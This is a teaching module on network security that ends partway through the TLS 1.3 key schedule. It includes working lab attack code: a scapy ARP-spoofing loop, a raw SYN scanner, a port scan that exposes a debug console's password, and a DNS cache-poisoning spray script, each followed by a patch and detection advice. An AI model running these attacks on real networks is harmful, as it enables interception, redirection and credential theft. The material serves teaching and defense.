# Module 02 — Networking Deep Dive for Security Engineers

> Every remote attack is, at bottom, bytes arriving on a socket. As a software engineer you mostly see the network through `fetch()` and gRPC stubs, and the layers below are someone else's problem. Attackers live in those layers: they forge ARP replies to sit between you and the gateway, race DNS answers to redirect your traffic, scan your ranges for the one port nobody remembered, and present certificates to clients that forgot to check them. This module goes down to the bytes: Ethernet, ARP, IP, TCP, UDP, DNS, and TLS 1.3 field by field. It shows how each protocol's trust assumptions get abused, and what actually fixes them (and what only looks like a fix). After it, "the network" stops being a black box and becomes something you can read, reason about and defend.

## Learning objectives

- **Explain** the OSI and TCP/IP models and place any protocol, attack or control on the right layer.
- **Decode** Ethernet, ARP, IPv4, TCP, UDP and DNS headers by hand from a hex dump.
- **Explain** the TCP three-way handshake and state machine, and how SYN floods, RST injection and port scans use them.
- **Exploit** an exposed service found with a connect() scanner, and **compare** connect and SYN scans at the packet level.
- **Exploit** DNS cache poisoning against a predictable resolver, and **patch** it with source-port/TXID randomization and response validation. Explain where DNSSEC and DoH fit.
- **Walk through** the TLS 1.3 handshake byte by byte, including the key schedule, and explain exactly what certificate validation checks.
- **Exploit** a TLS client that skips verification with an active MITM, and **patch** it.
- **Explain** ARP spoofing, NAT, stateful firewalls, and VPNs including WireGuard's design, and **design** network controls that don't rely on "the internal network is safe".

## Prerequisites

- Module 01 (trust boundaries).
- Linux shell, Python 3. Optional but highly recommended: `tcpdump`, Wireshark, `nmap`, `dig`, `openssl`, `ss`, `ip`.
- Root in a VM/container for raw-socket and tcpdump exercises.

---

## 1. Mental model: layers, encapsulation and where trust lives

### 1.1 OSI vs TCP/IP

```
   OSI (7 layers, a teaching model)          TCP/IP (4 layers, what's implemented)
  ┌───────────────────────────────┐        ┌────────────────────────────────────┐
  │ 7 Application  HTTP, DNS, SSH │        │                                    │
  │ 6 Presentation TLS*, encoding │        │ Application   HTTP, DNS, TLS*, SSH │
  │ 5 Session      (sessions)     │        │                                    │
  ├───────────────────────────────┤        ├────────────────────────────────────┤
  │ 4 Transport    TCP, UDP, QUIC │        │ Transport     TCP, UDP (QUIC/UDP)  │
  ├───────────────────────────────┤        ├────────────────────────────────────┤
  │ 3 Network      IP, ICMP       │        │ Internet      IPv4, IPv6, ICMP     │
  ├───────────────────────────────┤        ├────────────────────────────────────┤
  │ 2 Data link    Ethernet, ARP  │        │ Link          Ethernet, Wi-Fi, ARP │
  │ 1 Physical     cables, radio  │        │                                    │
  └───────────────────────────────┘        └────────────────────────────────────┘
   * TLS sits between transport and application; people argue about its layer. It doesn't matter.
```

Security engineers use layer numbers as shorthand: an "L4 load balancer" routes on IP/port, an "L7 WAF" parses HTTP, an "L2 attack" (ARP spoofing) only works on the local segment.

### 1.2 Encapsulation

When your code calls `send(b"GET / ...")`, each layer wraps the payload in its own header:

```
 ┌────────────┬──────────┬──────────┬────────────────────────────┬─────┐
 │ Ethernet   │ IPv4     │ TCP      │ TLS record (encrypted HTTP) │ FCS │
 │ 14 bytes   │ 20+ bytes│ 20+ bytes│                            │ 4 B │
 └────────────┴──────────┴──────────┴────────────────────────────┴─────┘
   dst MAC      src/dst IP  src/dst port   ← only this is protected by TLS
   src MAC      TTL, proto  seq/ack, flags
   EtherType    checksum    window
```

The security lesson is in the picture: **TLS protects the payload, not the headers.** Everything outside it (MACs, IPs, ports, TCP flags, packet sizes, timing, the SNI (the site name, in every TLS version unless ECH is used), and in TLS ≤1.2 also the server certificate) is visible and, unless something else protects it, forgeable.

### 1.3 The trust assumptions of the old protocols

The core internet protocols were designed for a cooperative network:

| Protocol | Authenticates the sender? | Consequence |
|---|---|---|
| Ethernet | No (MAC is self-declared) | MAC spoofing, CAM table flooding |
| ARP | No | ARP spoofing → on-path position on a LAN |
| IP | No (source address is self-declared) | IP spoofing for one-way attacks (DoS reflection, blind injection) |
| TCP | Only by "you can see my sequence numbers" | Off-path injection if ISNs are predictable; on-path attackers can inject freely |
| UDP | No | Spoofing is trivial; reflection/amplification DDoS |
| DNS (classic) | Only TXID + port matching | Cache poisoning |
| BGP | No (without RPKI) | Route hijacks |

Everything modern (TLS, SSH, WireGuard, DNSSEC, RPKI) is a retrofit that adds cryptographic authentication *on top of* these. Your design rule follows directly: **never make a security decision based on network-layer identity (IP, MAC, port) alone.** Authenticate cryptographically at the application or transport layer.

> **Interview tip:** "Is IP-allowlisting a security control?" Good answer: it reduces attack surface (fewer sources can even reach the service) and is useful defense in depth, but it isn't authentication. Source IPs can be spoofed for one-way traffic, shared via NAT/proxies/cloud egress, and are reachable from anything compromised inside the allowed range.

---

## 2. Link layer: Ethernet and ARP

### 2.1 Ethernet II frame

```
  0      6      12   14                                    14+N   +4
 ┌──────┬──────┬────┬──────────────────────────────────────┬──────┐
 │ dst  │ src  │type│ payload (46-1500 bytes, MTU)          │ FCS  │
 │ MAC  │ MAC  │    │                                      │ CRC32│
 └──────┴──────┴────┴──────────────────────────────────────┴──────┘
   type: 0x0800 IPv4, 0x86DD IPv6, 0x0806 ARP, 0x8100 802.1Q VLAN tag
```

A **switch** learns which MAC lives on which port by watching source MACs (the CAM table) and forwards frames only to the right port. Attacks:
- **MAC flooding:** send frames from thousands of random source MACs to overflow the CAM table. Many switches then fail open into hub mode and flood all frames everywhere. Mitigation: port security (max MACs per port).
- **MAC spoofing:** claim someone else's MAC to bypass MAC-based "auth" (captive portals, MAC allowlists). Mitigation: 802.1X (EAP) port authentication.
- **VLAN hopping:** double-tagging (outer tag = native VLAN, stripped by the first switch, inner tag = target VLAN) or switch spoofing via DTP. Mitigation: don't use the native VLAN for users, disable DTP.

### 2.2 ARP: how IP finds MAC

To send to 192.168.1.1 on the local segment, the host needs its MAC. ARP asks the whole segment:

```
ARP packet (28 bytes for IPv4 over Ethernet), inside an Ethernet frame with type 0x0806
 ┌──────────────┬──────────────┬─────┬─────┬────────┐
 │ HTYPE=1 (eth)│ PTYPE=0x0800 │HLEN=6│PLEN=4│ OPER   │ 1=request, 2=reply
 ├──────────────┴──────────────┴─────┴─────┴────────┤
 │ Sender MAC (6)   Sender IP (4)                    │
 │ Target MAC (6)   Target IP (4)                    │
 └───────────────────────────────────────────────────┘

  host A: "who-has 192.168.1.1? tell 192.168.1.20"   (broadcast ff:ff:ff:ff:ff:ff)
  router: "192.168.1.1 is-at aa:bb:cc:00:00:01"        (unicast reply)
  A caches 192.168.1.1 → aa:bb:cc:00:00:01             (ip neigh show)
```

### 2.3 ARP spoofing (ARP cache poisoning)

ARP has no authentication, and most stacks accept **unsolicited** replies ("gratuitous ARP") and update their cache. So an attacker on the same LAN tells the victim "the gateway is at *my* MAC" and tells the gateway "the victim is at *my* MAC":

```
 Before:                                   After poisoning:
  victim ───────────▶ gateway               victim ──▶ attacker ──▶ gateway
  (gw IP → gw MAC)                          (gw IP → ATTACKER MAC)
                                            gateway ──▶ attacker ──▶ victim
                                            (victim IP → ATTACKER MAC)
 attacker enables ip_forward so traffic still flows: now on-path, sees and can modify everything
```

Vulnerable "code" is the protocol itself. The exploit, for an authorized lab network only, looks like this with scapy:

```python
from scapy.all import ARP, Ether, sendp
# tell victim: "gateway IP is at my MAC" (op=2 reply), repeat every 2 s to beat refreshes
pkt = Ether(dst=victim_mac) / ARP(op=2, psrc=gateway_ip, hwsrc=my_mac, pdst=victim_ip, hwdst=victim_mac)
sendp(pkt, iface="eth0", inter=2, loop=1)
```

What being on-path gets the attacker: everything that isn't cryptographically protected (plaintext HTTP, DNS, SMB without signing, LLMNR/NBT-NS answers), plus the ability to attempt TLS MITM. The lab in section 7 shows why TLS with verification stops that and TLS without verification doesn't.

**Mitigations (layered):**

| Control | How it works | Limits |
|---|---|---|
| Dynamic ARP Inspection (DAI) on switches | Switch drops ARP replies that don't match the DHCP snooping binding table (IP↔MAC↔port) | Needs managed switches and DHCP snooping |
| Static ARP entries | Pin gateway MAC on critical hosts | Doesn't scale; breaks on hardware changes |
| 802.1X + port security | Only authenticated devices get on the segment | Insider/compromised authenticated host |
| Private VLANs / client isolation (Wi-Fi) | Clients can't talk to each other at L2 | Gateway still a target |
| **End-to-end encryption with authentication** (TLS, SSH, WireGuard) | On-path position yields only ciphertext | Metadata; clients that skip verification |

**Detecting it in production:** `arpwatch` or IDS (Zeek, Suricata) alerting on IP→MAC changes for the gateway; many gratuitous ARP replies from one MAC; two IPs mapping to the same MAC.

IPv6 has the same problem with **Neighbor Discovery** (NDP spoofing, rogue Router Advertisements; mitigations are RA Guard and SEND). Tools like `mitm6` abuse IPv6 being enabled-but-unmanaged on Windows networks to become the DNS server via DHCPv6.

---

## 3. Network layer: IP and ICMP

### 3.1 IPv4 header

```
  0                   1                   2                   3
  0 1 2 3 4 5 6 7 8 9 0 1 2 3 4 5 6 7 8 9 0 1 2 3 4 5 6 7 8 9 0 1
 +-------+-------+---------------+-------------------------------+
 |Version|  IHL  |    DSCP/ECN   |          Total Length         |
 +-------+-------+---------------+-----+-------------------------+
 |         Identification        |Flags|     Fragment Offset     |
 +---------------+---------------+-----+-------------------------+
 |  Time to Live |    Protocol   |        Header Checksum        |
 +---------------+---------------+-------------------------------+
 |                       Source Address                          |
 +---------------------------------------------------------------+
 |                    Destination Address                        |
 +---------------------------------------------------------------+
   Protocol: 1 ICMP, 6 TCP, 17 UDP, 50 ESP, 47 GRE
   example: 45 00 00 3c 1c 46 40 00 40 06 b1 e6 c0 a8 01 14 5d b8 d8 22
            v4/IHL5  len60  id   DF   ttl64 TCP chksum  192.168.1.20  93.184.216.34
```

Security-relevant fields:
- **Source address:** set by the sender, not verified by routers. **IP spoofing** works for one-way traffic (you never see replies). It powers reflection/amplification DDoS: spoof the victim's IP, send a small request to a UDP service with a big response (DNS ANY, NTP monlist, memcached at up to 50,000×), and the reflectors flood the victim. Mitigation at ISPs: **BCP 38** ingress filtering (drop packets whose source isn't in the customer's range).
- **TTL:** decremented per hop; `traceroute` maps paths using ICMP Time Exceeded. TTL values in responses fingerprint OSes (64 Linux, 128 Windows, 255 network gear).
- **Fragmentation (ID, flags, offset):** historic source of IDS evasion (overlapping fragments reassembled differently by IDS and host), teardrop-style crashes, and DNS cache poisoning via fragment injection (spoof the second fragment of a large DNS response, which carries no TXID). Modern guidance: avoid fragmentation and set DF.

### 3.2 Private ranges and special addresses

| Range | Use | Security note |
|---|---|---|
| 10/8, 172.16/12, 192.168/16 | RFC 1918 private | Not routable on the internet, but not "trusted" either |
| 127/8, ::1 | Loopback | SSRF targets (Module 10): `http://127.0.0.1:2375` Docker API |
| 169.254/16 | Link-local | **169.254.169.254 = cloud metadata service**, the #1 SSRF target (Module 13) |
| 100.64/10 | CGNAT | Tailscale and carriers use it |
| 0.0.0.0 | "any" when binding | `bind("0.0.0.0")` exposes on every interface; the lab services bind 127.0.0.1 |

### 3.3 ICMP

Echo (ping), Destination Unreachable (type 3; code 3 = port unreachable is how UDP scanners detect closed ports), Time Exceeded (traceroute), Redirect (type 5: can reroute a host's traffic; disable acceptance with `net.ipv4.conf.all.accept_redirects=0`). Blocking *all* ICMP breaks Path MTU Discovery (Fragmentation Needed messages), causing mysterious hangs on large transfers. Filter selectively.

---

## 4. Transport layer: TCP and UDP

### 4.1 TCP header

```
  0                   1                   2                   3
  0 1 2 3 4 5 6 7 8 9 0 1 2 3 4 5 6 7 8 9 0 1 2 3 4 5 6 7 8 9 0 1
 +-------------------------------+-------------------------------+
 |          Source Port          |       Destination Port        |
 +-------------------------------+-------------------------------+
 |                        Sequence Number                        |
 +---------------------------------------------------------------+
 |                    Acknowledgment Number                      |
 +-------+-------+-+-+-+-+-+-+-+-+-------------------------------+
 |Offset |  Rsv  |C|E|U|A|P|R|S|F|            Window             |
 +-------+-------+-+-+-+-+-+-+-+-+-------------------------------+
 |           Checksum            |         Urgent Pointer        |
 +-------------------------------+-------------------------------+
 |       Options (MSS, SACK, window scale, timestamps)           |
 +---------------------------------------------------------------+
   flags byte: CWR ECE URG ACK PSH RST SYN FIN
   SYN = 0x02, ACK = 0x10, SYN|ACK = 0x12, RST = 0x04, RST|ACK = 0x14, FIN|ACK = 0x11
```

### 4.2 Handshake and teardown

```
   client                                        server (LISTEN)
     │ SYN  seq=x                                   │
     │──────────────────────────────────────────────▶│  SYN_RCVD (half-open; in SYN queue)
     │              SYN/ACK  seq=y, ack=x+1         │
     │◀──────────────────────────────────────────────│
     │ ACK  seq=x+1, ack=y+1                         │
     │──────────────────────────────────────────────▶│  ESTABLISHED (moved to accept queue)
     │ ...data...                                    │
     │ FIN                                           │
     │──────────────────────────────────────────────▶│  CLOSE_WAIT
     │                       ACK                     │
     │◀──────────────────────────────────────────────│
     │                       FIN                     │  LAST_ACK
     │◀──────────────────────────────────────────────│
     │ ACK                                           │
     │──────────────────────────────────────────────▶│  CLOSED
   TIME_WAIT (2×MSL) then CLOSED
```

### 4.3 State machine (the parts that matter for security)

```
                         ┌───────────┐
             passive open│  CLOSED   │active open / send SYN
              ┌──────────┤           ├───────────┐
              ▼          └───────────┘           ▼
         ┌─────────┐   rcv SYN / snd SYN,ACK  ┌──────────┐
         │ LISTEN  │─────────────────────────▶│ SYN_RCVD │
         └─────────┘                          └────┬─────┘
              ▲                    rcv ACK of SYN  │        ┌──────────┐ rcv SYN,ACK /
              │                                    ▼        │ SYN_SENT │ snd ACK
              │                              ┌─────────────┐◀┴──────────┘
              │                              │ ESTABLISHED │
              │                              └──┬───────┬──┘
              │                    close/snd FIN│       │rcv FIN/snd ACK
              │                       ┌─────────▼┐     ┌▼───────────┐
              │                       │FIN_WAIT_1│     │ CLOSE_WAIT │
              │                       └────┬─────┘     └─────┬──────┘
              │                   ...FIN_WAIT_2, TIME_WAIT   close/snd FIN → LAST_ACK → CLOSED
   RST in any synchronized state (with an acceptable seq) → CLOSED immediately
```

### 4.4 How TCP breaks

| Attack | Mechanism | Defense |
|---|---|---|
| **SYN flood** | Send many SYNs (often spoofed sources), never ACK. Server's SYN queue fills with half-open entries, and legitimate SYNs are dropped. | **SYN cookies:** the server encodes the connection state in its ISN (a MAC of the 4-tuple, a time counter and MSS), keeps no state until the ACK proves the client got the SYN/ACK. `net.ipv4.tcp_syncookies=1`. Plus upstream scrubbing / anycast. |
| **Off-path injection / hijack** | Guess the sequence number to inject data or RST into someone else's connection. Mitnick (1994) exploited predictable ISNs. | Random ISNs (RFC 6528); RFC 5961 "challenge ACK" makes blind RST/SYN injection require an exact seq match. Ultimately: TLS, since injected bytes fail the MAC. |
| **On-path RST injection** | An on-path middlebox sends RST to both ends (used by national firewalls for censorship) | TLS can't prevent a RST (TCP headers aren't authenticated). QUIC encrypts and authenticates most transport headers. |
| **Side channels** | e.g. CVE-2016-5696: a global challenge-ACK rate limit leaked whether a guessed 4-tuple existed, enabling off-path hijacks | Randomized limits (fixed in Linux 4.7) |
| **Slowloris** (L7 but TCP-shaped) | Open many connections, send headers very slowly, exhaust server connection slots | Timeouts, per-IP limits, event-driven servers, reverse proxy buffering |

### 4.5 UDP

```
 +----------------+----------------+
 |  Source Port   |   Dest Port    |
 +----------------+----------------+
 |     Length     |    Checksum    |
 +----------------+----------------+   8 bytes. No handshake, no sequence numbers, no state.
```

No handshake means a spoofed source IP costs nothing, which makes UDP the basis of **reflection/amplification** DDoS and of off-path DNS spoofing (section 6). QUIC (HTTP/3) runs over UDP but adds address validation (Retry tokens) and a 3× anti-amplification limit before the client's address is validated.

---

## 5. Port scanning

A port scan answers "what is listening, and what is it?" It's the first step of nearly every external attack and of every attack-surface inventory you run on yourself.

### 5.1 Scan types

| Scan | Packets | Open | Closed | Filtered | Needs root | Notes |
|---|---|---|---|---|---|---|
| **TCP connect** (`nmap -sT`) | full handshake via `connect()` | connect succeeds | ECONNREFUSED (RST) | timeout | no | Logged by the application; slow-ish |
| **SYN / half-open** (`-sS`) | SYN, read reply, never ACK | SYN/ACK | RST/ACK | no reply / ICMP unreachable | yes (raw socket) | Default nmap scan as root; app never sees accept() |
| **UDP** (`-sU`) | empty or protocol-specific payload | reply (or silence) | ICMP port unreachable | silence | yes | Slow: ICMP is rate-limited; silence is ambiguous |
| FIN / NULL / Xmas | odd flag combos | no reply | RST (per RFC 793) | no reply | yes | Evades some stateless filters; Windows replies RST to all |
| ACK scan (`-sA`) | ACK | RST (unfiltered) | RST (unfiltered) | no reply | yes | Maps firewall rules, not open ports |
| Idle/zombie (`-sI`) | spoofed SYNs + IP-ID side channel of a third host | — | — | — | yes | Scans without sending from your IP |

### 5.2 How it works in code

The lab's connect scanner, essentials only:

```python
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.settimeout(0.5)
rc = s.connect_ex((host, port))         # kernel does SYN → SYN/ACK → ACK
if rc == 0:                    state = "open"; banner = s.recv(256)
elif rc == errno.ECONNREFUSED: state = "closed"   # got RST
else:                          state = "filtered" # timeout / unreachable
```

And the SYN scanner builds the TCP header itself (`exploit/syn_scan.py`):

```python
hdr = struct.pack("!HHIIHHHH", sport, dport, seq, 0, (5 << 12) | SYN, 64240, 0, 0)
pseudo = struct.pack("!4s4sBBH", inet_aton(src), inet_aton(dst), 0, 6, len(hdr))
hdr = hdr[:16] + struct.pack("!H", checksum(pseudo + hdr)) + hdr[18:]
raw.sendto(hdr, (dst, 0))     # replies: SYN/ACK = open, RST = closed; our kernel RSTs the SYN/ACK
```

### 5.3 The vulnerability it finds: forgotten listeners

```python
# vulnerable/services.py: a dev-only console that shipped to production
serve(a.base + 7, Debug)          # TCP, no auth, `env` prints DB_PASSWORD
```

```
$ python3 exploit/scan.py 127.0.0.1 18200-18260 --loot
  18207/tcp open   debug-console: DEBUG CONSOLE v0.3 (dev build, no auth)
  [loot] DB_PASSWORD=hunter2-prod-7f3a
EXPLOIT SUCCEEDED
```

Patched: off by default, Unix-domain socket in a 0700 directory, output redacted:

```python
if os.environ.get("DEBUG_CONSOLE") == "1":
    srv = socketserver.ThreadingUnixStreamServer(os.path.join(mkdtemp(), "console.sock"), Debug)
```

**Why it works:** no network reachability means no network attacker. Real-world equivalents: Java JMX/RMI, Node `--inspect=0.0.0.0`, Spring Boot Actuator `/env` and `/heapdump`, Redis/Elasticsearch/MongoDB without auth on `0.0.0.0`, Docker API on 2375, Kubelet on 10250, Jupyter without a token. All of them have caused real breaches.

**Detecting it in prod:** continuous external attack-surface scanning (your own nmap/masscan, or Shodan/Censys monitoring for your ranges) diffed against an allowlist; `ss -lntp` from the host agent; cloud security-group analysis.

> **In production:** bind to `127.0.0.1` or a Unix socket by default, and make "listen on all interfaces" an explicit, reviewed choice. Use a debug port only through `kubectl port-forward` or SSH tunnels that require authentication.

---

## 6. DNS

### 6.1 Resolution

```
  stub (your laptop)        recursive resolver               authoritative servers
  getaddrinfo()             (ISP, 8.8.8.8, 1.1.1.1,
  /etc/resolv.conf           corporate, VPC resolver)
      │  A? www.bank.test        │
      │─────────────────────────▶│  cache miss
      │                          │── A? www.bank.test ──▶ root (.)          "ask .test NS: a.nic.test"
      │                          │── A? www.bank.test ──▶ .test TLD         "ask bank.test NS: ns1.bank.test (+glue IP)"
      │                          │── A? www.bank.test ──▶ ns1.bank.test     "www.bank.test A 93.184.216.34 TTL 300"
      │◀─────────────────────────│  cache it for 300 s
      │  93.184.216.34           │
```

- The **stub** trusts whatever its configured resolver says (it doesn't validate DNSSEC itself, usually).
- The **recursive resolver** walks the hierarchy and **caches** answers for their TTL. Caching is what makes poisoning so valuable: one forged answer serves every user of that resolver until the TTL expires.

### 6.2 The message format (RFC 1035)

```
Header (12 bytes)
 +--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+
 |                      ID (TXID)                |
 |QR|  Opcode   |AA|TC|RD|RA| Z      |   RCODE   |
 |                    QDCOUNT                    |
 |                    ANCOUNT                    |
 |                    NSCOUNT                    |
 |                    ARCOUNT                    |
 +--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+
Question: QNAME (04 'bank' 04 'test' 00)  QTYPE (00 01 = A)  QCLASS (00 01 = IN)
Answer RR: NAME (c0 0c = pointer to offset 12) TYPE CLASS TTL(4) RDLENGTH(2) RDATA

Example query (27 bytes):
 1a 2b 01 00 00 01 00 00 00 00 00 00 04 62 61 6e 6b 04 74 65 73 74 00 00 01 00 01
 └TXID┘└flags┘ QD=1                   4  b  a  n  k  4  t  e  s  t  0  A     IN
```

### 6.3 Cache poisoning: how it breaks

Over UDP, a resolver matches a response to its outstanding query by: source IP and port of the reply, destination port (the resolver's source port), TXID, and question. An **off-path** attacker can't see the query, so they must guess the unknown values and land a forged reply before the real one.

**The vulnerable resolver** (lab `vulnerable/resolver.py`):

```python
self.out.bind(("127.0.0.1", src_port))          # BUG 1: one fixed source port
self.txid = (self.txid + 1) & 0xFFFF            # BUG 2: sequential TXIDs
data, _src = self.out.recvfrom(512)             # BUG 3: never checks who sent it
if r["id"] != self.txid: continue               #        or that the question matches
for rname, ip, ttl in r["answers"]:             # BUG 4: caches whatever came back
    self.cache[rname] = (ip, time.time() + ttl)
```

**The exploit:** make the resolver query a domain you control to learn the current TXID and port, trigger a lookup of the victim name, then spray forged replies with the next few TXIDs:

```python
ask(resolver, "probe1.attacker.test")           # our NS logs sport=18303 txid=4232
ask(resolver, "probe2.attacker.test")           # ... txid=4233  → sequential!
send(query("bank.test"), resolver)              # trigger
for k in range(1, 51):                          # beat the 300 ms RTT
    spray.sendto(response(4233 + k, "bank.test", "6.6.6.6", ttl=86400), ("127.0.0.1", 18303))
ask(resolver, "bank.test")                      # → 6.6.6.6 from cache. Every user is now redirected.
```

**History:** before 2008, many resolvers used a fixed source port, so only the 16-bit TXID protected them. Dan **Kaminsky** showed that by querying *random nonexistent subdomains* (`a1.bank.com`, `a2.bank.com`…), an attacker gets unlimited races without waiting for TTLs. The forged replies carry an authority section that delegates the entire `bank.com` zone to the attacker's name server. Poisoning took seconds. The industry-wide emergency patch was **source-port randomization**.

**The patched resolver:**

```python
txid  = secrets.randbits(16)                     # CSPRNG TXID
qname = randomize_case(name)                     # DNS 0x20: bAnK.tEsT
out.bind(("127.0.0.1", 0))                       # new random ephemeral port per query
if (src != server or not r["qr"] or r["id"] != txid
        or r["qname"] != qname or r["qtype"] != A):
    continue                                     # drop forged/stray, keep waiting
good = [rr for rr in answers if rr.name == name] # bailiwick: only what we asked for
```

**Why it works:** the forger must now guess port (about 2^15) × TXID (2^16) × case bits within one RTT: on the order of 2^31 and up packets per attempt, instead of 1.

**What it doesn't cover:** on-path attackers, who see everything; fragmentation attacks; port-inference side channels (SAD DNS, 2020); NATs that de-randomize ports. Real fixes for those are below.

**Detection:** resolver counters for unexpected replies (Unbound `unwanted-reply-threshold`); Zeek `dns_unmatched_reply`; alert when critical domains resolve outside expected IP ranges.

### 6.4 DNSSEC

DNSSEC adds **signatures**, not encryption. Each zone signs its record sets:

```
 . (root)          DNSKEY (KSK, ZSK)   ← trust anchor configured in every validating resolver
   │  DS record for "test" = hash(test's KSK), signed by root's ZSK (RRSIG)
 test.             DNSKEY              ← verified via the DS in the parent
   │  DS for bank.test, signed by test's ZSK
 bank.test.        DNSKEY
   └─ www.bank.test A 93.184.216.34  + RRSIG(A) signed by bank.test's ZSK
```

A validating resolver checks the chain from the root down. A forged A record fails signature verification, even from an on-path attacker. Non-existence is proven with **NSEC/NSEC3** records (NSEC allows zone walking; NSEC3 uses hashed names, still crackable offline; "compact denial"/NSEC "black lies" are used by big providers).

Limits: it only protects zones that are signed and resolvers that validate. The last mile (stub → resolver) is usually not validated. It adds operational risk (expired signatures, botched key rollovers take a domain offline), and it provides no confidentiality.

### 6.5 Encrypted DNS: DoT, DoH, DoQ

| | Port | Transport | Protects | Doesn't protect |
|---|---|---|---|---|
| DNS over TLS (DoT, RFC 7858) | 853/tcp | TLS | stub ↔ resolver privacy + integrity | resolver ↔ authoritative; trust in the resolver itself |
| DNS over HTTPS (DoH, RFC 8484) | 443/tcp | HTTPS | same, and blends in with web traffic | same; enterprise visibility (bypasses corporate DNS filtering, a C2 favorite) |
| DNS over QUIC (DoQ, RFC 9250) | 853/udp | QUIC | same, lower latency | same |

DoH/DoT and DNSSEC are complementary: one secures the channel to your resolver, the other secures the data from the zone owner.

> **In production:** for corporate networks, run your own validating resolvers, force endpoints to use them (block outbound 53/853 and known DoH endpoints, or use the browsers' enterprise policies), log queries (DNS logs are one of the highest-value detection sources: C2 beacons, DGA domains, DNS tunneling), and sign your own zones if your registrar and DNS host make it operationally safe.

### 6.6 Other DNS attacks you should know

- **Subdomain takeover:** `shop.example.com CNAME example-shop.herokuapp.com`, the Heroku app gets deleted, an attacker registers that name and serves content on your subdomain (with cookies scoped to `.example.com`!). Detect dangling CNAMEs continuously.
- **DNS rebinding:** attacker's domain resolves first to their server (TTL 0), then to `127.0.0.1`/internal IPs. The browser's same-origin policy considers both the same origin, so JS can talk to internal services. Defenses: validate the `Host` header, require auth on local services, resolvers that block private IPs in public answers.
- **DNS tunneling / exfiltration:** data encoded in query names (`base32chunk.evil.com`). Detect by query length/entropy and volume per domain.
- **NXDOMAIN / random subdomain floods (water torture)** against authoritative servers.
- **Registrar/account hijack:** the easiest "DNS attack": steal the registrar login and change NS records. Use registrar lock and MFA.

---

## 7. TLS 1.3

TLS gives you three things: **confidentiality** (only the endpoints read it), **integrity** (tampering is detected), and **authentication** (at least of the server, via certificates). The lab demonstrates that the third is what makes the first two meaningful.

### 7.1 The handshake at a glance (1-RTT, full handshake)

```
 Client                                                         Server
 ClientHello
   + key_share (X25519 public key)
   + supported_versions (0x0304)
   + signature_algorithms, server_name (SNI), alpn
                              ──────────▶
                                                           ServerHello
                                                + key_share (server X25519 public)
                                                + supported_versions (0x0304)
                                 ── both now compute ECDHE shared secret → handshake keys ──
                                                  {EncryptedExtensions}   (ALPN, …)
                                                  {Certificate}           (chain)
                                                  {CertificateVerify}     (signature over transcript)
                                                  {Finished}              (HMAC over transcript)
                              ◀──────────
 {Finished}
                              ──────────▶
 [Application Data]          ◀─────────▶          [Application Data]

  {} = encrypted with handshake traffic keys     [] = encrypted with application traffic keys
```

Compared with TLS 1.2: one round trip instead of two; the server certificate is **encrypted**; only AEAD ciphers and only (EC)DHE key exchange, so **forward secrecy is mandatory** (static RSA key exchange is gone); renegotiation, compression, custom DH groups, CBC/MAC-then-encrypt and RC4 are all removed; and the handshake transcript is signed, which kills the downgrade attacks of the 1.2 era (FREAK, Logjam).

### 7.2 ClientHello, byte by byte

A realistic (abbreviated) ClientHello as it appears on the wire:

```
16                      record type: handshake (22)
03 01                   legacy record version "TLS 1.0" (ignored; for middleboxes)
00 f8                   record length (248)
  01                    handshake type: ClientHello
  00 00 f4              handshake length (244)
  03 03                 legacy_version = TLS 1.2 (real version negotiated in an extension)
  e3 1f ... 9a  (32)    random: 32 bytes from the client's CSPRNG
  20                    legacy_session_id length (32)
  5a 7c ... 01  (32)    fake session id (middlebox compatibility mode)
  00 06                 cipher_suites length (6 bytes = 3 suites)
    13 01               TLS_AES_128_GCM_SHA256
    13 02               TLS_AES_256_GCM_SHA384
    13 03               TLS_CHACHA20_POLY1305_SHA256
  01 00                 compression methods: 1 method, "null"
  00 a5                 extensions length
    00 00 00 0e         ext server_name (SNI), len 14
      00 0c 00 00 09 62 61 6e 6b 2e 74 65 73 74     host_name "bank.test"   ← PLAINTEXT
    00 0a 00 06         ext supported_groups
      00 04 00 1d 00 17                             x25519, secp256r1
    00 0d 00 08         ext signature_algorithms
      00 06 04 03 08 04 04 01                       ecdsa_secp256r1_sha256, rsa_pss_rsae_sha256, rsa_pkcs1_sha256
    00 10 00 0b         ext ALPN
      00 09 08 68 74 74 70 2f 31 2e 31              "http/1.1"
    00 2b 00 03         ext supported_versions
      02 03 04                                      list: TLS 1.3
    00 2d 00 02         ext psk_key_exchange_modes
      01 01                                         psk_dhe_ke
    00 33 00 26         ext key_share
      00 24 00 1d 00 20 <32 bytes>                  x25519 public key
```

Things to notice:
- **SNI is plaintext** in a normal ClientHello. Network observers (and censors) see which site you're visiting. **Encrypted Client Hello (ECH)** fixes this by encrypting an inner ClientHello to a key published in DNS (HTTPS RR).
- The client **guesses** the key-exchange group and sends a key share up front. If the server doesn't support it, it replies with a HelloRetryRequest (a ServerHello with a special fixed `random` value), costing one extra round trip.
- Version negotiation moved into `supported_versions` because middleboxes broke when the version field changed. That's also why the legacy fields and the fake session ID exist ("protocol ossification").

### 7.3 ServerHello

```
16 03 03 00 7a          handshake record
  02 00 00 76           ServerHello
  03 03                 legacy_version
  <32 random bytes>     server random. If a TLS 1.3 server negotiates TLS 1.2 or lower,
                        the last 8 bytes are "DOWNGRD\x01"/"DOWNGRD\x00": a downgrade sentinel
                        that 1.3-capable clients check (the random is signed, so it can't be removed)
  20 <32 bytes>         echo of session id
  13 01                 chosen suite: TLS_AES_128_GCM_SHA256
  00                    compression null
  00 2e                 extensions
    00 2b 00 02 03 04   supported_versions: TLS 1.3 selected
    00 33 00 24 00 1d 00 20 <32 bytes>  key_share: server's x25519 public key
14 03 03 00 01 01       ChangeCipherSpec (meaningless in 1.3; middlebox compatibility)
17 03 03 ...            application_data records that actually contain the encrypted handshake
```

From here on, everything is in records of type `0x17` (application_data). The real content type is hidden *inside* the encryption, so an observer can't even tell handshake messages from data.

### 7.4 The key schedule

Both sides now compute the X25519 shared secret `(EC)DHE = X25519(my_private, their_public)` and run HKDF (RFC 5869) with the transcript hash:

```
             0 (no PSK)
             │
   0 ──▶ HKDF-Extract ──▶ Early Secret
                               │
                     Derive-Secret(., "derived", "")
                               ▼
  (EC)DHE ──▶ HKDF-Extract ──▶ Handshake Secret
                               ├─ Derive-Secret(., "c hs traffic", CH..SH) ─▶ client_handshake_traffic_secret
                               ├─ Derive-Secret(., "s hs traffic", CH..SH) ─▶ server_handshake_traffic_secret
                     Derive-Secret(., "derived", "")
                               ▼
